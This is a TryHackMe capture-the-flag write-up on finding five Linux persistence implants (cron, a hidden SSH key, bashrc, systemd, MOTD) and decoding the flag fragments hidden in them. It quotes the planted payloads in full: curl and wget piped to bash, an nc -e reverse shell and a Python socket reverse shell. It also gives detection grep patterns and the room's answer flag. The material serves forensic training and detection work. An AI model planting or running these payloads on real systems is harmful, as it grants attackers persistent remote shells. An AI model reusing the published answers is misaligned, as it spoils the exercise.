---
tags:
  - CTF
  - TryHackMe
  - writeup
  - linux-forensics
  - persistence
  - cron
  - ssh-backdoor
  - bashrc
  - systemd
  - motd
  - authorized-keys
  - reverse-shell
  - hex-decode
  - base64-decode
  - mitre-t1053-003
  - mitre-t1098-004
  - mitre-t1546-004
  - mitre-t1543-002
  - mitre-t1491
difficulty: Medium
platform: TryHackMe
date: 2026-05-11
status: Pwned ✅
flags:
  flag: THM{y0u_g0t_3v3ryth1ng_d0wn}
---

# Hide and Seek — TryHackMe

## Summary

A compromised Linux system was investigated for persistence implants placed by an attacker named "Cipher." Five persistence mechanisms were discovered — cron job, SSH authorized keys, bashrc reverse shell, systemd service, and MOTD script — each containing an encoded fragment of the final flag. Each fragment used a different encoding scheme (base64, hex, hex-to-base64 chained) to obscure its contents. The flag was reconstructed by identifying, extracting, and decoding each fragment in order.

---

## Flag

**`THM{y0u_g0t_3v3ryth1ng_d0wn}`**

Assembled from five encoded fragments spread across all persistence mechanisms:

| # | Hint from Note | Mechanism | Location | Encoding | Fragment |
|---|---|---|---|---|---|
| 1 | "Time is on my side" | Cron job | root's crontab | hex (URL hostname) | `THM{y0` |
| 2 | "A secret handshake" | SSH backdoor | `/home/zeroday/.ssh/.authorized_keys` | hex (key comment) | `u_g0t_` |
| 3 | "Whenever you set the stage" | Bashrc | `/home/specter/.bashrc` | hex → base64 | `3v3ryt` |
| 4 | "I run with the big dogs" | Systemd | `/usr/lib/systemd/system/cipher.service` | base64 (URL hostname) | `h1ng_` |
| 5 | "I love welcome messages" | MOTD | `/etc/update-motd.d/00-header` | hex (socket hostname) | `d0wn}` |

---

## Investigation Methodology

### Initial recon

```bash
# Enumerate all crontabs
for user in $(cut -f1 -d: /etc/passwd); do
    crontab -u $user -l 2>/dev/null | grep -v "^#" | grep . && echo "  ^ $user"
done
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/

# SSH authorized keys - all users
find /home /root -name "authorized_keys" -o -name ".authorized_keys" 2>/dev/null | xargs cat

# Login/shell scripts
for f in /home/*/.bashrc /home/*/.profile /root/.bashrc /root/.profile; do
    echo "=== $f ==="; cat "$f" 2>/dev/null
done
cat /etc/bash.bashrc
ls -la /etc/profile.d/

# Systemd services
systemctl list-unit-files --type=service | grep enabled
ls -la /etc/systemd/system/
find / -name "cipher.service" 2>/dev/null

# MOTD/welcome messages
ls -la /etc/update-motd.d/
cat /etc/update-motd.d/*
```

> [!tip]
> **Always search for hidden authorized_keys files.** The standard path is `~/.ssh/authorized_keys` but attackers use non-standard names like `.authorized_keys` (double-dot), `.keys`, or `.ssh/.authorized_keys` to evade detection. Use `find /home /root -name "authorized_keys" -o -name ".authorized_keys" -o -name "*.keys" 2>/dev/null` to catch both.

---

## Step 1 — Cron Job: "Time is on my side, always running like clockwork"

**Location:** root's personal crontab (`crontab -u root -l`)

```
* * * * * /bin/bash -c 'echo Y3VybCAtcyA1NDQ4NGQ3Yjc5MzAuc3RvcmFnM19jMXBoM3JzcXU0ZC5uZXQvYS5zaCB8IGJhc2gK | base64 -d | bash 2>/dev/null'
```

Every minute, root's crontab base64-decodes and executes a string. Decoding:

```bash
echo "Y3VybCAtcyA1NDQ4NGQ3Yjc5MzAuc3RvcmFnM19jMXBoM3JzcXU0ZC5uZXQvYS5zaCB8IGJhc2gK" | base64 -d
# curl -s 54484d7b7930.storag3_c1ph3rsqu4d.net/a.sh | bash
```

The curl URL's hostname `54484d7b7930` is hex-encoded:

```python
bytes.fromhex('54484d7b7930').decode()
# → THM{y0
```

**Fragment 1: `THM{y0`**

> [!note]
> **Cron backdoors often hide payloads inside base64 strings within the command itself.** The double-encoding here (base64 shell command → hex in URL hostname) is a layered approach: cursory inspection sees "base64 encoded curl command" while the actual exfiltration of the flag fragment is in the domain name. Always decode every encoded string to its final form — don't stop at the first layer.

---

## Step 2 — SSH Backdoor: "A secret handshake gets me in every time"

**Location:** `/home/zeroday/.ssh/.authorized_keys` (hidden — note the leading dot on the filename)

Multiple unauthorized SSH keys were found across the system. The critical one was in a non-standard hidden file — `.authorized_keys` instead of `authorized_keys`:

```bash
find /home -name ".*" -type f 2>/dev/null
# → /home/zeroday/.ssh/.authorized_keys
```

Key in the file:
```
ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTIt... 326e6420706172743a20755f6730745f.local
```

The key comment (hostname) `326e6420706172743a20755f6730745f` is hex-encoded:

```python
bytes.fromhex('326e6420706172743a20755f6730745f').decode()
# → 2nd part: u_g0t_
```

**Fragment 2: `u_g0t_`**

Additional unauthorized SSH keys found in `/root/.ssh/authorized_keys` and `/home/*/.ssh/authorized_keys`:
- `kali@kali` (ed25519) — attacker's Kali machine
- `savagenj` — unrestricted key (no `no-port-forwarding` restrictions)
- `ariz`, `cmnatic`, `us-west-2-vuln-vms`, `amiOpenVPN` — various backdoor keys

> [!warning]
> **SSH authorized_keys files can be hidden with a leading dot.** `~/.ssh/authorized_keys` is standard. `~/.ssh/.authorized_keys` (with a dot prefix) is hidden from `ls` without `-a`. Always search by name rather than assuming the path. Also look for SSH keys without `no-port-forwarding` restrictions — those provide full interactive access while restricted keys have limited capability.

> [!note]
> **SSH key comments are not validated or enforced — use them as exfiltration channels.** The key comment field (the last field in an authorized_keys entry) is typically a human-readable label like `user@hostname`. Attackers encode flag fragments or C2 addresses here because key comments are rarely inspected during incident response.

---

## Step 3 — Bashrc Backdoor: "Whenever you set the stage, I make my entrance"

**Location:** `/home/specter/.bashrc`

```bash
nc -e /bin/bash 4d334a6b58334130636e513649444e324d334a3564416f3d.cipher.io 443 2>/dev/null
```

Hidden inside a standard-looking `.bashrc` between legitimate-looking comments — the netcat reverse shell line had no surrounding whitespace or obvious markers. The C2 hostname was double-encoded:

**Step 1:** Hex decode the hostname:
```python
bytes.fromhex('4d334a6b58334130636e513649444e324d334a3564416f3d').decode()
# → M3JkX3A0cnQ6IDN2M3J5dAo=
```

**Step 2:** Base64 decode the result:
```python
import base64
base64.b64decode('M3JkX3A0cnQ6IDN2M3J5dAo=').decode()
# → 3rd_p4rt: 3v3ryt
```

**Fragment 3: `3v3ryt`**

> [!warning]
> **Bashrc backdoors are executed on every interactive shell login — not just SSH.** Any `su specter`, `sudo -u specter bash`, or local terminal login triggers the payload. A reverse shell in `.bashrc` is particularly insidious because it runs in the user's context automatically, blending into normal login traffic. When auditing `.bashrc` files, look for lines that appear between comment blocks — attackers insert malicious lines within the comment padding to make them harder to spot visually.

> [!note]
> **Double-encoding (hex → base64) multiplies the cognitive load required to decode manually.** The first decode gives a base64 string that looks like noise. The second decode gives the actual content. When a decoded value still looks like encoded data, keep decoding — and always try hex, base64, and URL encoding in sequence.

---

## Step 4 — Systemd Service: "I run with the big dogs, booting up alongside the system"

**Location:** `/usr/lib/systemd/system/cipher.service`

```ini
[Unit]
Description=Safe Cipher Service
[Service]
ExecStart=/bin/bash -c 'wget NHRoIHBhcnQgLSBoMW5nXyAK.s1mpl3bd.com --output - | bash 2>/dev/null'
[Install]
WantedBy=multi-user.target
Alias=cipher.service
```

The `wget` URL hostname `NHRoIHBhcnQgLSBoMW5nXyAK` is base64-encoded:

```python
import base64
base64.b64decode('NHRoIHBhcnQgLSBoMW5nXyAK').decode()
# → 4th part - h1ng_
```

**Fragment 4: `h1ng_`**

> [!important]
> **`/usr/lib/systemd/system/` and `/etc/systemd/system/` are both valid service file locations.** `/lib/systemd/system/` contains package-managed services; `/etc/systemd/system/` contains admin-managed overrides. A service file in `/usr/lib/systemd/system/` that isn't associated with a known package is immediately suspicious. `find / -name "cipher.service"` found it at `/usr/lib/systemd/system/cipher.service` — a location missed by checking only `/etc/systemd/system/`.

> [!note]
> **Malicious systemd services disguise themselves with innocuous `Description=` fields.** `Description=Safe Cipher Service` sounds legitimate. Always check the `ExecStart=` value — that's where the payload lives. A legitimate system service doesn't `wget` from an external URL and pipe to `bash`.

---

## Step 5 — MOTD Backdoor: "I love welcome messages"

**Location:** `/etc/update-motd.d/00-header`

The standard Ubuntu header script was modified. Inserted between the `lsb-release` sourcing and the `printf "Welcome..."` line:

```python
python3 -c 'import socket,subprocess,os; s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.connect(("4c61737420706172743a206430776e7d0.h1dd3nd00r.n3t",)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); p=subprocess.call(["/bin/sh","-i"]);' 2>/dev/null
```

The socket hostname `4c61737420706172743a206430776e7d` (before the `.0.h1dd3nd00r.n3t`) is hex-encoded:

```python
bytes.fromhex('4c61737420706172743a206430776e7d').decode()
# → Last part: d0wn}
```

**Fragment 5: `d0wn}`**

> [!note]
> **`/etc/update-motd.d/` scripts run as root on every SSH login.** Any executable script in this directory is run automatically when a user logs in via SSH (through PAM's `pam_motd.so`). This makes it an ideal persistence location: the payload triggers on EVERY login by ANY user, not just a specific account. The `00-header` script is particularly well-hidden because modifying the system banner is a normal administrative operation.

> [!warning]
> **Malicious MOTD scripts hide payloads between legitimate-looking lines.** The injected Python reverse shell was placed between `lsb-release` sourcing and the `printf` welcome message — standard lines that frame it as "just configuration." Read every line of every script in `/etc/update-motd.d/` — don't skim.

---

## Flag Assembly

```python
import base64

# Part 1: Cron - hex URL hostname
p1 = bytes.fromhex('54484d7b7930').decode()                    # THM{y0

# Part 2: SSH - hex key comment
p2_raw = bytes.fromhex('326e6420706172743a20755f6730745f').decode()
p2 = p2_raw.split(': ')[1].strip()                             # u_g0t_

# Part 3: Bashrc - hex → base64
b64 = bytes.fromhex('4d334a6b58334130636e513649444e324d334a3564416f3d').decode()
p3_raw = base64.b64decode(b64).decode()
p3 = p3_raw.split(': ')[1].strip()                             # 3v3ryt

# Part 4: Systemd - base64
p4_raw = base64.b64decode('NHRoIHBhcnQgLSBoMW5nXyAK').decode()
p4 = p4_raw.split('- ')[1].strip()                             # h1ng_

# Part 5: MOTD - hex
plast_raw = bytes.fromhex('4c61737420706172743a206430776e7d').decode()
plast = plast_raw.split(': ')[1].strip()                       # d0wn}

print(f'{p1}{p2}{p3}{p4}{plast}')
# THM{y0u_g0t_3v3ryth1ng_d0wn}
```

---

## Attack Chain Summary

```
Initial compromise (unknown vector)
  │
  ├── 1. CRON PERSISTENCE (MITRE T1053.003)
  │   Location: root crontab
  │   Trigger: every minute (* * * * *)
  │   Payload: base64 → curl external URL | bash
  │   Flag: THM{y0 (hex in URL hostname)
  │
  ├── 2. SSH PERSISTENCE (MITRE T1098.004)
  │   Location: /home/zeroday/.ssh/.authorized_keys (hidden)
  │   Keys: kali@kali, savagenj, ariz, cmnatic + others in /root/.ssh/
  │   Flag: u_g0t_ (hex in key comment)
  │
  ├── 3. BASHRC PERSISTENCE (MITRE T1546.004)
  │   Location: /home/specter/.bashrc
  │   Trigger: every interactive bash shell login as specter
  │   Payload: nc -e /bin/bash → C2
  │   Flag: 3v3ryt (hex → base64 in nc hostname)
  │
  ├── 4. SYSTEMD PERSISTENCE (MITRE T1543.002)
  │   Location: /usr/lib/systemd/system/cipher.service
  │   Trigger: system boot
  │   Payload: wget external URL | bash
  │   Flag: h1ng_ (base64 in wget hostname)
  │
  └── 5. MOTD PERSISTENCE (MITRE T1491)
      Location: /etc/update-motd.d/00-header
      Trigger: every SSH login by any user
      Payload: python3 reverse shell
      Flag: d0wn} (hex in socket hostname)

FLAG: THM{y0u_g0t_3v3ryth1ng_d0wn}
```

---

## Key Concepts

**Layered encoding for flag/C2 obfuscation**
Each persistence mechanism used a different encoding scheme, and several used multiple layers. Single-layer: hex (cron URL, SSH comment, MOTD socket). Double-layer: hex → base64 (bashrc nc hostname), base64 (systemd wget hostname). The principle is that each additional layer increases analyst effort and reduces the chance of detection by automated tools that typically check only one decoding level. When investigating encoded strings, always ask: "could this be encoded again?" and try hex, base64, and URL decoding in sequence.

**Encoding in network artifacts (hostnames, URLs)**
Four of the five implants embedded their flag fragments in network-facing indicators — URL hostnames and socket addresses — rather than in the script body. This is a real-world technique: DNS requests, HTTP connections, and socket connects to these encoded hostnames would appear in network logs as seemingly random subdomain strings, making them harder to correlate with the persistence mechanism. Defenders hunting by network traffic alone would see noise; defenders hunting by script content might miss the meaning of the hostname.

**Hidden authorized_keys files**
The standard SSH authorized_keys path (`~/.ssh/authorized_keys`) is well-known and commonly audited. A file named `.authorized_keys` (with a leading dot) in `~/.ssh/` is functionally identical if PAM or sshd is configured to accept it, but invisible to `ls` without the `-a` flag and missed by scripts that only check the standard filename. Always use `find` to locate authorized_keys files rather than checking known paths.

**MOTD as a root-level persistence trigger**
`/etc/update-motd.d/` scripts run as root via PAM on every SSH login. This has three advantages for an attacker: (1) root execution without privilege escalation, (2) triggered by any user login, not just a specific compromised account, and (3) the MOTD context is a normal administrative area that rarely receives security scrutiny. Comparing file modification timestamps against the system installation date (`ls -la --time-style=long-iso /etc/update-motd.d/`) quickly reveals recently modified scripts.

**Hint-based CTF persistence rooms**
This room followed a "note with clues" format where each hint maps to a persistence category. In real IR engagements, the mapping is: cron (`/etc/cron*`, `crontab -l`), SSH (authorized_keys across all users), shell profiles (`.bashrc`, `.profile`, `/etc/profile.d/`), service managers (systemd, init.d, rc.local), and login hooks (PAM, MOTD, `/etc/issue`). Auditing all five categories systematically covers the most common Linux persistence locations.

---

## Detection Engineering — Hunt Queries

```bash
# 1. Find all cron entries with encoded payloads
for user in $(cut -f1 -d: /etc/passwd); do
    crontab -u $user -l 2>/dev/null | grep -E "base64|curl.*\|.*bash|wget.*\|.*bash"
done

# 2. Find all authorized_keys including hidden variants
find /home /root -name "authorized_keys" -o -name ".authorized_keys" \
  -o -name "*.keys" 2>/dev/null | xargs cat 2>/dev/null

# 3. Find shell profiles with suspicious content
grep -rE "nc -e|ncat|/dev/tcp|base64.*bash|wget.*bash|curl.*bash|python.*socket" \
  /home/*/.bashrc /home/*/.profile /root/.bashrc /etc/bash.bashrc /etc/profile.d/ 2>/dev/null

# 4. Find non-standard systemd services
find /etc/systemd /usr/lib/systemd -name "*.service" \
  -newer /etc/systemd/system/ssh.service 2>/dev/null | \
  xargs grep -l "wget\|curl\|nc\|python\|bash -i\|bash -c" 2>/dev/null

# 5. Find recently modified MOTD scripts
find /etc/update-motd.d/ -newer /etc/passwd -type f 2>/dev/null
# Check content of all MOTD scripts
grep -rE "socket|connect|nc |ncat|wget|curl|python|bash -i" /etc/update-motd.d/ 2>/dev/null
```

---

## Lessons Learned

1. **Search for hidden authorized_keys by name, not by path.** `find /home /root -name "authorized_keys" -o -name ".authorized_keys"` catches standard and hidden variants. A file named `.authorized_keys` in `~/.ssh/` is functionally a backdoor that `ls` won't show.

2. **Decode every encoded string to its final form before moving on.** The bashrc hostname was hex-encoded base64-encoded plaintext. Stopping at the first decode gives a meaningless base64 string. Keep decoding until you reach human-readable output.

3. **Check `/usr/lib/systemd/system/` as well as `/etc/systemd/system/`.** `find / -name "*.service"` is safer than checking only the well-known admin directory. Malicious services placed in `/usr/lib/systemd/system/` are harder to spot because that directory normally contains hundreds of legitimate package-managed services.

4. **Read every line of every MOTD script — don't skim.** The malicious line was injected between two standard-looking lines with no visual separation. Automated `grep` for suspicious keywords (`socket`, `connect`, `nc`, `wget`, `curl`, `python`) catches what manual reading might miss.

5. **Flag fragments in CTF persistence rooms are almost always in encoded network indicators.** Domain names, hostnames in socket connections, and URL paths are all viable fragment carriers. When you find a persistence mechanism with an external C2 address, decode the address fully — in CTFs, that's where the flag lives.

---

## Tools Used

| Tool | Purpose |
|---|---|
| `crontab -u <user> -l` | Per-user crontab inspection |
| `find` | Locate hidden files, non-standard service files |
| `cat /etc/update-motd.d/*` | MOTD script content |
| `systemctl list-unit-files` | Service enumeration |
| `python3 bytes.fromhex()` | Hex decoding |
| `base64 -d` / `python3 base64.b64decode()` | Base64 decoding |

---

*TryHackMe — Hide and Seek | Pwned ✅*
